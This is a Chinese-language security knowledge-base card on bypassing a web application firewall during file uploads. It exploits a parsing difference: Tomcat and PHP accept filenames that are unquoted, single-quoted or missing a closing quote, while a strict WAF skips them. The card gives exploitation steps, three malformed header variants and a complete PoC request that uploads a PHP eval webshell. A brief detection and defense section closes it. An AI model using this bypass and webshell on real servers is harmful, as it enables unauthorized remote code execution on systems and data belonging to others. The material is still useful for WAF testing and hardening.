---
id: web-generic-file-upload-multipart-filename-quote-compat-waf-parser-differential
title: multipart filename 引号宽容解析差异：Tomcat/PHP 能解析无引号、缺右引号、单引号的 filename，WAF 按标准双引号取不到文件名就放行
type: scenario
domain: web
path: web/generic/file-upload
technique: multipart-filename-quote-compat-waf-parser-differential
tags:
- web
- file-upload
- waf-bypass
- multipart
- parser-differential
- filename
- tomcat
- php
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:05:36+08:00'
  notes: 已对照原文 3.3.5 节核对：无引号/缺右引号/单引号 filename 的容器兼容解析差异与原文三种写法一致；与 newline 变体卡机制不同，append_scenario 差异成立；未本地复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-multipart-filename-quote-compat-waf-parser-differential/
draft: false
kb_aliases:
- filename 无引号绕过
- filename='abc.php' 单引号
- 缺右引号 filename
- filename 引号兼容性
- 协议解析不一致 文件名
---

## 一句话结论

multipart 协议的标准写法是 `filename="abc.php"`，但 Tomcat、PHP 等容器解析时会做兼容：`filename=abc.php`（无引号）、`filename="abc.php`（缺右引号）、`filename='abc.php'`（单引号）都能正确解析出文件名；WAF 只按协议标准（成对双引号）解析，解析不到文件名就不做上传后缀/类型检查，于是带可执行后缀的文件通过 WAF、被后端按原文件名落盘。

## 原理

- 解析器宽容度不同：WAF 的 multipart 解析常严格按标准要求 `filename="..."` 成对双引号；Tomcat、PHP 等后端解析器对无引号、单引号包裹、缺失右引号的 filename 也能取到值（读到分隔符/行尾为止）。
- WAF 取不到 filename 时没有可匹配的目标，常见实现直接放行该上传请求，文件上传规则整体不生效。
- 后端却用自己解析出的 filename 保存文件，于是非标准引号写法里的 `.php`/`.jsp` 等后缀绕过了 WAF 的后缀检测。

## 触发条件

- 存在文件上传接口，前置 WAF 按严格标准解析 `Content-Disposition` 中的 filename。
- 后端为 Tomcat/PHP 等对 filename 引号宽容的容器/解析器。
- 上传文件按原文件名/后缀落盘到 Web 可访问目录。

## 利用步骤

1. 拦截一个 multipart 上传请求。
2. 把 `Content-Disposition` 的 filename 改为非标准形式之一：
   - `Content-Disposition: form-data; name="file"; filename=abc.php`
   - `Content-Disposition: form-data; name="file"; filename="abc.php`
   - `Content-Disposition: form-data; name="file"; filename='abc.php'`
3. 发送请求；WAF 解析不到标准 filename 放行，Tomcat/PHP 仍取到 `abc.php` 落盘。
4. 访问上传文件验证执行。

## PoC

```http
POST /upload HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename='abc.php'
Content-Type: application/octet-stream

<?php eval($_POST["x"]);?>
------x--
```

## 变体与关联

- 关联：[[web-generic-file-upload-php-content-disposition-parser-differential-waf-bypass]]（PHP rfc1867 无引号 filename 遇 `;` 截断、重复 filename 后值覆盖、引号内反斜杠被吞）、[[web-generic-file-upload-multipart-duplicate-filename-waf-aspx-bypass]]（同一 part 重复 Content-Disposition/filename）、[[web-generic-file-upload-dotnet-multipart-parser-differential-waf-bypass]]（.NET 宽松 multipart 解析）、[[web-generic-file-upload-filename-newline-chunked-suffix-waf-bypass]]（filename 换行剥离）。
- 变体：三种非标准引号形式可单用或组合；不同后端（Tomcat/PHP）落盘命名规则不同，需按目标验证。
- 边界：WAF 若与后端使用同一宽容解析器，或对畸形 filename 直接拒绝（而非放行），则失效。

## 检测与防御

- 防御：WAF 与后端统一 filename 解析规则，对不符合标准的 filename 直接拒绝；服务端强制安全后缀白名单并重命名落盘文件。
- 检测：流量中出现 `filename=` 后不接成对双引号的请求；上传文件名后缀与 Content-Type/业务不符的告警。
